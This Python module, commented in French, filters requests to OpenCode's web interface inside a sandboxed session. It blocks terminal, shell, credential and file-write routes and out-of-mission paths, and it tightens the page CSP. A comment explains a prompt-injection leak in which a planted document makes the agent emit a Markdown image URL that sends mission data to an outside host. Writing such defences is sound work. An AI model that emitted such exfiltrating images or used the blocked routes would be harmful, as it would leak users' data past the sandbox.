"""Requêtes vers OpenCode refusées par la porte d'une session : l'utilisateur reste dans la mission.

L'interface web d'OpenCode (1.x comme 2.x) expose plus que la conversation et la lecture des
fichiers de la mission : un terminal (shell sous le compte de l'agent, donc écriture dans la
mission), des commandes shell directes, l'appairage et le tunnel public, la connexion
d'identifiants, d'intégrations ou de serveurs MCP, l'écriture de fichiers, et une API de fichiers
qui accepte un autre dossier que celui de la mission. refused() dit pourquoi une requête est
refusée (None : relayée), d'après sa méthode, son chemin, ses en-têtes et son corps JSON.
Bibliothèque standard seulement.
"""

import json
import os
import re
from urllib.parse import parse_qsl, unquote, urlsplit

# Routes refusées quelle que soit la méthode (préfixe /api : OpenCode 2.x).
BLOCKED = re.compile(
    r"^/(?:api/)?pty(?:/|$)"  # terminal
    r"|^/api/experimental/persistent-pty(?:/|$)"
    r"|^/(?:api/)?session/[^/]+/shell$"  # commande shell lancée par l'utilisateur
    r"|^/(?:api/)?pair(?:/|$)|^/auth(?:/|$)"  # appairage, identifiants des fournisseurs (1.x : PUT /auth/{id})
    r"|^/api/(?:credential|integration/[^/]+/connect|experimental/integration)(?:/|$)"
    r"|^/api/experimental/(?:browser/tunnel|fs/write|client-mcp|mcp|machine|push|space"
    r"|config|session/import)"
    r"|^/api/(?:debug|vcs/init)(?:/|$)"  # vcs/init : un .git dans l'espace cache les conversations
)
# Routes en lecture seule : seule la méthode GET passe (l'interface 2.x liste terminaux, shells et
# automatisations à l'ouverture d'une conversation ; il n'y en a aucun à lister).
READ_ONLY = re.compile(r"^/(?:api/)?(?:mcp|config|project|plugin|websearch|shell)(?:/|$)"
                       r"|^/api/worktree(?!/refresh$)|^/api/experimental/(?:session/[^/]+/terminal|automation)(?:/|$)"
                       r"|^/experimental/worktree(?:/|$)|^/api/permission(?:/|$)|^/api/session/[^/]+/permission$")
RULE_KEYS = {"permissions", "permission"}  # règles de l'agent : celles de la session, jamais élargies
DIRECTORY_KEYS = {"directory", "cwd", "worktree"}
FILE_KEYS = {"uri", "url"}
MAX_BODY = 32 * 1024 * 1024  # corps lu par la porte avant relais (pièces jointes en data: comprises)


def _inside(value: str, work: str) -> bool:
    target = os.path.realpath(os.path.join(work, value))
    return target == work or target.startswith(work.rstrip(os.sep) + os.sep)


def _file_url(value: str) -> str | None:
    return unquote(urlsplit(value).path) if value.lower().startswith("file:") else None


def _json_paths(data, found: list[str]) -> None:
    """Dossiers (directory, cwd), fichiers (file: dans uri, url) et règles (None) d'un corps JSON."""
    if isinstance(data, dict):
        for key, value in data.items():
            if isinstance(value, str) and key in DIRECTORY_KEYS:
                found.append(value)
            elif isinstance(value, str) and key in FILE_KEYS and _file_url(value) is not None:
                found.append(_file_url(value))
            elif key in RULE_KEYS and value:
                found.append(None)  # règles de permission envoyées par l'utilisateur
            else:
                _json_paths(value, found)
    elif isinstance(data, list):
        for item in data:
            _json_paths(item, found)


def refused(method: str, target: str, headers, body: bytes | None, work: str) -> str | None:
    """Raison du refus de la requête, ou None ; work : dossier de la mission (chemin réel)."""
    work = os.path.realpath(work)
    parts = urlsplit(target)
    path = unquote(parts.path)
    if BLOCKED.search(path):
        return "fonction d'OpenCode non autorisée dans une session (terminal, shell, identifiants, écriture)"
    if READ_ONLY.search(path) and method.upper() != "GET":
        return "fonction d'OpenCode en lecture seule dans une session (configuration, shells, terminaux, automatisations)"
    paths = [value for key, value in parse_qsl(parts.query, keep_blank_values=True)
             if key in DIRECTORY_KEYS or key.endswith("[directory]") or key == "path"]
    paths += [value for key, value in headers.items() if key.lower() == "x-opencode-directory"]
    base = next((p for p in paths if p), work)
    if path.startswith("/api/fs/read/"):  # 2.x : chemin du fichier dans l'adresse
        paths.append(os.path.join(base, path[len("/api/fs/read/"):]))
    if body:
        try:
            _json_paths(json.loads(body), paths)
        except ValueError:
            pass  # corps illisible : OpenCode le refusera
    if None in paths:
        return "règles de permission de l'agent non modifiables depuis une session"
    for value in paths:
        if value and not _inside(value if os.path.isabs(value) else os.path.join(base, value), work):
            return "dossier ou fichier hors de la mission"
    return None


# Politique de sécurité des pages d'OpenCode relayées au navigateur. OpenCode 2.4.3 envoie img-src https: et
# connect-src * : une image Markdown d'une réponse de l'agent (![](https://hote/?d=...)), qu'un document piégé
# peut lui faire écrire, ferait sortir un extrait de la mission par le navigateur de l'utilisateur, hors de la
# NetworkPolicy des sessions. La porte n'admet que l'origine de la session pour les images, médias, connexions.
LOCAL_ONLY = {"img-src": "'self' data: blob:", "media-src": "'self' data: blob:", "connect-src": "'self'",
              "font-src": "'self' data:", "frame-src": "'self' blob:", "object-src": "'none'",
              "base-uri": "'self'", "form-action": "'self'"}
DEFAULT_CSP = "default-src 'self'; script-src 'self'; style-src 'self' 'unsafe-inline'"


def page_csp(value: str | None) -> str:
    """CSP d'OpenCode resserrée : directives de chargement et d'envoi limitées à l'origine de la session."""
    kept = []
    for part in (value or DEFAULT_CSP).split(";"):
        name = part.strip().split(" ", 1)[0].lower()
        if name and name not in LOCAL_ONLY:
            kept.append(part.strip())
    return "; ".join(kept + [f"{name} {sources}" for name, sources in LOCAL_ONLY.items()])
